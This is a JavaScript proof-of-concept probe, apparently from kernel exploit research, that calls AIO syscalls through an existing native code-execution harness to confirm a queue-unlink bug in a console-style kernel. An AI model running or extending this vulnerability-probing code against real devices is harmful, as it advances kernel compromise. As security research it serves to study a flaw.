// probe528 — AIO first-submission unlink differential (safe, non-panicking).
//
// Static finding (research/subagent_aio_exit_unlink.md): `qe+0x04` is a
// per-mode monotonic sequence assigned from engine+mode*4+0x1d0, which is 0 at
// engine init. The first qe of a fresh mode gets qe+4 = 0 but is inserted into
// the A queue (engine+mode*0x10+0x40). The unlink helper 0x805bcac0 treats
// qe+4 == 0 as "on the B queue" (engine+mode*0x10+0x80) and searches only B,
// so it can never find the first qe; it returns 3 without unlinking.
//
// The same helper is called by aio_multi_cancel(666) at 0x805ba515 with
// expected_state=1. So a non-panicking differential is available: in one fresh
// mode, submit two state-1 reads, cancel both. The seq-0 (first) id should NOT
// cancel; the seq-1 id should. Outputs are compared; no exit-with-dangling, no
// reclaim, no panic shape. Any queued victim is completed and deleted in the
// cleanup round.
//
// ABI from probe134/probe433:
//   aio_submit_cmd(cmd, desc, count, mode, out_ids)  cmd 1 = READ, desc 0x28
//     desc: +0x00 offset, +0x08 nbytes, +0x10 buf, +0x18 unk, +0x20 fd
//   aio_multi_cancel(ids, count, out)
//   aio_multi_poll(ids, count, out)
//   aio_multi_delete(ids, count, out_errs)
const SYS = {
  socketpair: 135, write: 4, close: 6,
  aio_submit_cmd: 669, aio_multi_cancel: 666, aio_multi_poll: 664, aio_multi_delete: 662,
  nanosleep: 240, poll: 209,
};
const MODE_BLOCK = 1, MODE_VICT = 2;
let sv = 0, desc = 0, idsB = 0, idsV = 0, outC = 0, outP = 0, outD = 0, ubuf = 0, ts = 0, one = 0;
let fd = [0, 0, 0, 0, 0, 0, 0, 0];
let subRet = -2, canRet0 = -2, canRet1 = -2, pollRet = -2, delRet = -2;
let idB0 = -2, idB1 = -2, idV0 = -2, idV1 = -2;
let c0 = -1, c1 = -1, p0 = -1, p1 = -1, d0 = -1, d1 = -1;
function fillDesc(base, rdFd) {
  for (let i = 0; i < 0x28; i++) write8(base + i, 0);
  write64(base + 0x00, 0n);        // offset
  write64(base + 0x08, 0x100n);    // nbytes (blocks on empty pair)
  write64(base + 0x10, BigInt(ubuf));
  write64(base + 0x18, 0n);
  write32(base + 0x20, rdFd >>> 0);
}
function poc_prepare() {
  sv = malloc(0x40);          // 4 socketpairs = 8 fds
  desc = malloc(0x28 * 4);
  idsB = malloc(8);           // two blocker ids
  idsV = malloc(8);           // two victim ids
  outC = malloc(8);
  outP = malloc(8);
  outD = malloc(8);
  ubuf = malloc(0x100);
  ts = malloc(16);
  one = malloc(8); write8(one, 0x41);
  write64(ts, 0n); write64(ts + 8, 100000000n); // 100 ms: let the aiod complete the victims
  globalThis.POC_ROUNDS = 5;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const call = (rax, args, tag) => ({ rax, address: t.syscall_wrapper, args, tag });
  if (R === 0) {
    const calls = [];
    for (let i = 0; i < 4; i++) calls.push(call(SYS.socketpair, [1, 1, 0, sv + i * 8], 'sp' + i));
    calls.push(ER);
    return calls;
  }
  if (R === 1) {
    // Read-end fds are sv[2i]; write-ends sv[2i+1].
    fillDesc(desc + 0x00, fd[0]); // blocker 0
    fillDesc(desc + 0x28, fd[2]); // blocker 1
    fillDesc(desc + 0x50, fd[4]); // victim 0 (seq 0 in mode 2)
    fillDesc(desc + 0x78, fd[6]); // victim 1 (seq 1 in mode 2)
    const calls = [
      call(SYS.aio_submit_cmd, [1, desc + 0x00, 1, MODE_BLOCK, idsB], 'subB0'),
      call(SYS.aio_submit_cmd, [1, desc + 0x28, 1, MODE_BLOCK, idsB + 4], 'subB1'),
      call(SYS.aio_submit_cmd, [1, desc + 0x50, 1, MODE_VICT, idsV], 'subV0'),
      call(SYS.aio_submit_cmd, [1, desc + 0x78, 1, MODE_VICT, idsV + 4], 'subV1'),
      ER,
    ];
    return calls;
  }
  if (R === 2) {
    // Workers are still blocked on the two idle mode-1 reads, so both victims
    // should still be state 1. Cancel them in submission order.
    return [
      call(SYS.aio_multi_cancel, [idsV, 1, outC], 'can0'),
      call(SYS.aio_multi_cancel, [idsV + 4, 1, outC + 4], 'can1'),
      ER,
    ];
  }
  if (R === 3) {
    // Release the blockers, then complete the victims and delete them.
    const calls = [
      call(SYS.write, [fd[1], one, 1], 'wB0'),
      call(SYS.write, [fd[3], one, 1], 'wB1'),
      call(SYS.write, [fd[5], one, 1], 'wV0'),
      call(SYS.write, [fd[7], one, 1], 'wV1'),
      call(SYS.nanosleep, [ts, 0], 'sleep'),
      call(SYS.aio_multi_poll, [idsV, 2, outP], 'poll'),
      call(SYS.aio_multi_delete, [idsV, 2, outD], 'del'),
      ER,
    ];
    return calls;
  }
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const u32 = (a) => { try { return read_uint32(read_memory(a, 4, 'r'), 0); } catch (e) { return -1; } };
  if (R === 0) {
    for (let i = 0; i < 8; i++) fd[i] = u32(sv + i * 4);
    beacon('P528R', `fds=${fd.join(',')}`);
    return false;
  }
  if (R === 1) {
    subRet = num(v[5]);
    idB0 = u32(idsB); idB1 = u32(idsB + 4); idV0 = u32(idsV); idV1 = u32(idsV + 4);
    beacon('P528S', `sub=${subRet}|idB=${idB0},${idB1}|idV=${idV0},${idV1}`);
    return false;
  }
  if (R === 2) {
    canRet0 = num(v[1]); canRet1 = num(v[2]);
    c0 = u32(outC); c1 = u32(outC + 4);
    beacon('P528C', `can0=${canRet0}/0x${(c0 >>> 0).toString(16)}|can1=${canRet1}/0x${(c1 >>> 0).toString(16)}`);
    return false;
  }
  if (R === 3) {
    pollRet = num(v[6]); delRet = num(v[7]);
    p0 = u32(outP); p1 = u32(outP + 4);
    d0 = u32(outD); d1 = u32(outD + 4);
    beacon('P528P', `poll=${pollRet}/0x${(p0 >>> 0).toString(16)},0x${(p1 >>> 0).toString(16)}|del=${delRet}/0x${(d0 >>> 0).toString(16)},0x${(d1 >>> 0).toString(16)}`);
    return false;
  }
  beacon('P528', `idV=${idV0},${idV1}|can=0x${(c0 >>> 0).toString(16)},0x${(c1 >>> 0).toString(16)}|poll=0x${(p0 >>> 0).toString(16)},0x${(p1 >>> 0).toString(16)}|del=0x${(d0 >>> 0).toString(16)},0x${(d1 >>> 0).toString(16)}`);
  return false;
}
function poc_finish() {}
